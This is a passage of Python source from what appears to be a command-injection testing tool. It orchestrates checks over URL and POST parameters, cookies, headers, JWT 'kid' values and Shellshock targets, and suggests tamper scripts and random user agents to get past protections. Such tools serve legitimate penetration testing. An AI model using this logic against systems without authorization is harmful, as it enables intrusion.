    cookies_checks(url, http_request_method, filename, timesec)
  finally:
    settings.INJECTION_LEVEL = level
    settings.apply_injection_level()

"""
Perform checks over the one extra header carrying a token with a 'kid', with the boundaries a cookie is tested with.
"""
def token_header_checks(url, http_request_method, filename, timesec):
  level = settings.INJECTION_LEVEL
  settings.INJECTION_LEVEL = settings.COOKIE_INJECTION_LEVEL
  settings.apply_injection_level()
  settings.CUSTOM_HEADERS_NAMES = [settings.JWT_KID_HEADER]
  kept = (menu.options.header, menu.options.headers, menu.options.auth_cred)
  try:
    custom_headers_checks(url, http_request_method, filename, timesec)
  finally:
    settings.CUSTOM_HEADERS_NAMES = []
    menu.options.header, menu.options.headers, menu.options.auth_cred = kept
    settings.INJECTION_LEVEL = level
    settings.apply_injection_level()

"""
Perform checks over HTTP Headers parameters.
"""
def headers_checks(url, http_request_method, filename, timesec):
  if checks.any_header_named(settings.TESTABLE_PARAMETERS_LIST) or \
    settings.INJECTION_MARKER_LOCATION.HTTP_HEADERS or \
    settings.HTTP_HEADERS_INJECTION:
    if not settings.SKIP_NON_CUSTOM_PARAMS:
      http_headers_injection(url, http_request_method, filename, timesec)

"""
Perform checks over custom HTTP Headers parameters.
"""
def custom_headers_checks(url, http_request_method, filename, timesec): 
  for name in range(len(settings.CUSTOM_HEADERS_NAMES)):
    if settings.ASTERISK_MARKER in settings.CUSTOM_HEADERS_NAMES[name].split(": ", 1)[1] and not settings.CUSTOM_INJECTION_MARKER:
      settings.CUSTOM_HEADER_INJECTION = False
    else:
      settings.CUSTOM_HEADER_NAME = settings.CUSTOM_HEADERS_NAMES[name].split(": ", 1)[0]
      # A value with more than one marker is one place per marker, each tested in a pass of its own.
      for value in parameters.header_injection_points(settings.CUSTOM_HEADERS_NAMES[name].split(": ", 1)[1].replace(settings.ASTERISK_MARKER, settings.INJECT_TAG)):
        header_name = parameters.header_point_name(settings.CUSTOM_HEADER_NAME.lower(), value)
        if checks.another_point_named(header_name, ignore_case=True) or checks.point_skipped(header_name, ignore_case=True):
          continue
        settings.CUSTOM_HEADER_INJECTION = True
        settings.HTTP_HEADER = check_parameter = header_name
        settings.CUSTOM_INJECTION_MARKER_PARAMETERS_LIST.append(check_parameter) if check_parameter not in settings.CUSTOM_INJECTION_MARKER_PARAMETERS_LIST else settings.CUSTOM_INJECTION_MARKER_PARAMETERS_LIST
        settings.CUSTOM_HEADER_VALUE = value
        # Read here, so what the value is written in is recognised before it is tested.
        if settings.INJECT_TAG not in value or settings.PARAMETER_ENCODINGS.get(header_name) == settings.ENCODING_JWT_KID:
          parameters.specify_custom_header_parameter(value)
        url, check_parameter = check_for_stored_sessions(url, check_parameter, http_request_method, settings.CUSTOM_HEADER_PLACE)
        try:
          if check_parameter != header_name or not injection_process(url, check_parameter, http_request_method, filename, timesec, settings.CUSTOM_HEADER_PLACE):
            settings.CUSTOM_HEADER_INJECTION = False
        except settings.NextParameterException:
          settings.CUSTOM_HEADER_INJECTION = False
      settings.CUSTOM_HEADERS_NAMES[name] = checks.remove_tags(settings.CUSTOM_HEADERS_NAMES[name])
  settings.CUSTOM_HEADER_INJECTION = False

"""
Perform checks across multiple HTTP components (URL parameters, POST data, cookies,
standard headers, and custom headers) to identify possible injection points.
"""
def perform_checks(url, http_request_method, filename):

  # Prepare whitespaces if multiple targets or stdin parsing is used,
  # and more than one whitespace character is defined. Keep only one.
  # The literal constant is what every whitespace tamper's own reclaim check compares against - a
  # URL-quoted one ('%20') never equals it, and so is never reclaimed, leaving it stuck underneath
  # whatever a tamper appends instead.
  if (settings.MULTI_TARGETS or settings.STDIN_PARSING) and \
     len(settings.WHITESPACES) > 1:
    settings.WHITESPACES = [settings.SINGLE_WHITESPACE]

  timesec = settings.TIMESEC

  # Handle authentication if both the authentication URL and the authentication data are provided.
  if menu.options.auth_url and menu.options.auth_data:
    authentication.authentication_process(http_request_method)
    try:
      response = headers.send_raw(url)
      try:
        main_content = response.read()
      finally:
        response.close()

      response = headers.send_raw(menu.options.auth_url)
      try:
        auth_content = response.read()
      finally:
        response.close()

      # Verify authentication success by comparing the response content of the main URL and the auth URL.
      if main_content == auth_content:
        err_msg = "Authentication failed using the specified credentials and URL."
        settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
        raise SystemExit(settings.EXIT_FAILURE)

    except (_urllib.error.URLError, _urllib.error.HTTPError) as err_msg:
      # Authentication request failed due to a connection or HTTP error.
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)

  # If only one of the required authentication options is provided, display an error and exit.
  elif menu.options.auth_url or menu.options.auth_data:
    err_msg = "Authentication requires specifying both '--auth-url' and '--auth-data' options."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

  # If shellshock testing is enabled, force the injection level to HTTP header level.
  if menu.options.shellshock:
    settings.INJECTION_LEVEL = settings.HTTP_HEADER_INJECTION_LEVEL
  else:
    # If the user specified a custom injection level and no custom marker is used,
    # set the level to the user-defined value.
    if settings.INJECTION_LEVEL != settings.DEFAULT_INJECTION_LEVEL and \
       not settings.CUSTOM_INJECTION_MARKER:
      settings.INJECTION_LEVEL = settings.USER_APPLIED_LEVEL

  proceed_non_custom = True
  
  # Perform custom marker-based checks if custom injection marker is enabled.
  if settings.CUSTOM_INJECTION_MARKER:
    proceed_non_custom = False

    # Perform checks over GET and POST parameters.
    if settings.INJECTION_MARKER_LOCATION.URL or \
       settings.INJECTION_MARKER_LOCATION.DATA:
      data_checks(url, http_request_method, filename, timesec)

    # Perform checks over cookie values.
    if settings.INJECTION_MARKER_LOCATION.COOKIE:
      cookies_checks(url, http_request_method, filename, timesec)

    # Perform checks over standard HTTP headers (User-Agent, Referer, Host).
    if settings.INJECTION_MARKER_LOCATION.HTTP_HEADERS:
      headers_checks(url, http_request_method, filename, timesec)

    # Perform checks over custom user-defined HTTP headers.
    if settings.INJECTION_MARKER_LOCATION.CUSTOM_HTTP_HEADERS:
      custom_headers_checks(url, http_request_method, filename, timesec)

    # Check if the injection marker is set in either URL or POST data (but not both)
    has_exclusive_marker = settings.INJECTION_MARKER_LOCATION.URL ^ settings.INJECTION_MARKER_LOCATION.DATA
    # Check if no injection marker is set in either URL or POST data
    has_no_marker = not settings.INJECTION_MARKER_LOCATION.URL and not settings.INJECTION_MARKER_LOCATION.DATA
    # If there’s user POST data and an exclusive marker, or no marker at all,
    # and no testable GET parameters, proceed with non-custom checks
    if has_exclusive_marker or has_no_marker:
      checks.process_non_custom()

  # Perform default (non-custom) injection checks if not explicitly skipped.
  if not settings.SKIP_NON_CUSTOM_PARAMS:
    # Disable custom injection mode before running default checks.
    settings.CUSTOM_INJECTION_MARKER = False

    # Perform checks over GET/POST parameters if allowed or marker is not set in URL/DATA.
    if settings.TESTABLE_PARAMETERS_LIST or \
       not settings.INJECTION_MARKER_LOCATION.URL or \
       not settings.INJECTION_MARKER_LOCATION.DATA:
      data_checks(url, http_request_method, filename, timesec)

    if proceed_non_custom:
      # Determine if we should perform cookie-based injection checks.
      cookie_check = (settings.TESTABLE_PARAMETERS_LIST or \
                      not settings.INJECTION_MARKER_LOCATION.COOKIE) and \
                      settings.INJECTION_LEVEL >= settings.COOKIE_INJECTION_LEVEL
      if cookie_check:
        settings.COOKIE_INJECTION = True
        cookies_checks(url, http_request_method, filename, timesec)
      elif settings.JWT_KID_COOKIE:
        token_cookie_checks(url, http_request_method, filename, timesec)
      if settings.JWT_KID_HEADER:
        token_header_checks(url, http_request_method, filename, timesec)

      # Whether a standard header was asked for by name, under any of the names it answers to.
      header_found = checks.any_header_named(settings.TESTABLE_PARAMETERS_LIST)

      # Decide if header-based injection should be tested.
      header_check = (settings.TESTABLE_PARAMETERS_LIST or \
                      not settings.INJECTION_MARKER_LOCATION.HTTP_HEADERS) and \
                      settings.INJECTION_LEVEL == settings.HTTP_HEADER_INJECTION_LEVEL or header_found

      if header_check:
        # Perform custom headers injection checks.
        settings.CUSTOM_HEADER_INJECTION = True
        custom_headers_checks(url, http_request_method, filename, timesec)

        settings.HTTP_HEADERS_INJECTION = True
        headers_checks(url, http_request_method, filename, timesec)

  # Return True if injection checks are active/enabled, False otherwise.
  return settings.INJECTION_CHECKER is not False


"""
General check on every injection technique.
"""
def do_check(url, http_request_method, filename):
  try:
    if settings.RECHECK_FILE_FOR_EXTRACTION:
      settings.RECHECK_FILE_FOR_EXTRACTION = False

    # Check for '--tor' switch.
    if menu.options.tor:
      if checks.technique_selected("t") or checks.technique_selected("f"):
        warn_msg = "It is highly recommended to avoid usage of switch '--tor' for "
        warn_msg += "time-based injections because of inherent high latency time."
        settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

    # Check target URL for CGI scripts vulnerable to Shellshock.
    checks.check_CGI_scripts(url)
    # Modules don't need a normal testable parameter to run.
    modules_handler.load_modules(url, http_request_method, filename)
    perform_checks(url, http_request_method, filename)
      
    # All injection techniques seems to be failed!
    if not settings.INJECTION_CHECKER and not settings.LOAD_SESSION:
      if settings.NOT_TESTABLE_PARAMETERS:
        err_msg = checks.nothing_tested_message()
      else:
        err_msg = "All tested parameters do not appear to be injectable."
        if settings.INJECTION_LEVEL < settings.HTTP_HEADER_INJECTION_LEVEL :
          err_msg += " Try to increase value for '--level' option"
          err_msg += " if you wish to perform more tests."
        if settings.USER_APPLIED_TECHNIQUE or settings.SKIP_TECHNIQUES:
          err_msg += " You can try to re-run without providing the option "
          if not settings.SKIP_TECHNIQUES :
            err_msg += "'--technique'."
          else:
            err_msg += "'--skip-technique'."
          untested = checks.untested_techniques()
          if untested:
            err_msg += " That would also test the " + untested + "."
        # A selection that leaves few boundaries, or none, is not something a target did - and what
        # was never sent cannot have been answered.
        if menu.options.test_filter or menu.options.test_skip:
          err_msg += " Only the payload boundaries "
          if menu.options.test_filter:
            err_msg += "matching '" + str(menu.options.test_filter) + "'"
            err_msg += " and " if menu.options.test_skip else ""
          if menu.options.test_skip:
            err_msg += "not matching '" + str(menu.options.test_skip) + "'"
          err_msg += " were sent, so this says nothing about the ones that were not."
        # A client forced with '--oob-transport' that the target does not have answers nothing, which
        # is the same silence a parameter that is not injectable produces.
        if menu.options.oob_transport and settings.OOB_CHANNEL is not None and settings.OOB_STATE is not True:
          err_msg += " Out-of-band testing was held to the '" + str(menu.options.oob_transport) + "' client by "
          err_msg += "'--oob-transport' and nothing came back, which is also how a target without that client answers."
        # A shell that complained about what it was given did run it, so what is missing is the way
        # the payload was put together rather than a way in.
        if settings.SHELL_ERROR_SEEN:
          err_msg += " The target answered with shell or interpreter errors while being tested, so the payload did reach one"
          if not menu.options.parse_errors:
            err_msg += " - the '--parse-errors' option shows what it said"
          err_msg += "."
        if not menu.options.eval_sink:
          err_msg += " Code injection was not tested; the '--eval' option tests for it."
        # The header one is only worth raising while the request still names this tool: a run that
        # already carries a browser's own - asked for, or settled by the evasion - has nothing to
        # gain by it. Said at all only where one of the two is left to suggest, since a run already
        # carrying both would otherwise be told to try something and not told what.
        suggestions = []
        if not menu.options.tamper:
          suggestions.append("use option '--tamper'")
        if not menu.options.random_agent and not settings.BROWSER_LIKE_HEADERS:
          suggestions.append("switch '--random-agent'")
        if suggestions:
          err_msg += " If you suspect that there is some kind of protection mechanism involved, maybe you could try to "
          err_msg += " and/or ".join(suggestions) + "."
        err_msg += checks.tamper_shell_feature_note()
        """
        A page that is mostly layout answers the comparison badly: what a command prints is a
        handful of characters against kilobytes of markup, so the two answers come back all but
        identical either way. Worth raising only here - before this, nothing has gone wrong yet.
        """
        if not menu.options.text_only and settings.ORIGINAL_PAGE:
          percent = checks.page_text_percent(settings.ORIGINAL_PAGE)
          if settings.DYNAMIC_MARKINGS:
            err_msg += " You can give it a go with the switch '--text-only', where the target page"
            err_msg += " has a low percentage of textual content (~" + str(round(percent, 2))
            err_msg += "% of page content is text)."
          elif percent < settings.LOW_TEXT_PERCENT:
            err_msg += " Please retry with the switch '--text-only', as this case looks like a"
            err_msg += " candidate for it: a low percentage of textual content (~" + str(round(percent, 2))
            err_msg += "% of page content is text), together with no parameter found to be dynamic."
        if settings.MULTI_TARGETS:
          err_msg += " Skipping to the next target."
      # Said out loud as the verdict it is, but kept out of the report's errors: a run that tested
      # everything it was asked to and found nothing is a run that worked.
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg, record=False))
      if not settings.MULTI_TARGETS:
        # What the run produced is written even where it found nothing: the traffic it sent and the
        # report of it are the output of a run that came up empty just as much as of one that did not,
        # and a run that found nothing is the one whose traffic is worth reading.
        checks.finish_target()
        logs.print_logs_notification(filename, url)
        common.show_http_error_codes()
        raise SystemExit(settings.EXIT_NOTHING_FOUND)
    elif settings.MULTI_TARGETS:
      checks.finish_target()
      logs.print_logs_notification(filename, url)
    else:
      # Summary, deferred actions, os-shell entry, log notice and exit all happen in quit().
      checks.quit(filename, url, hard_exit=False)

  except KeyboardInterrupt:
    checks.handle_early_interrupt(filename, url)

# eof
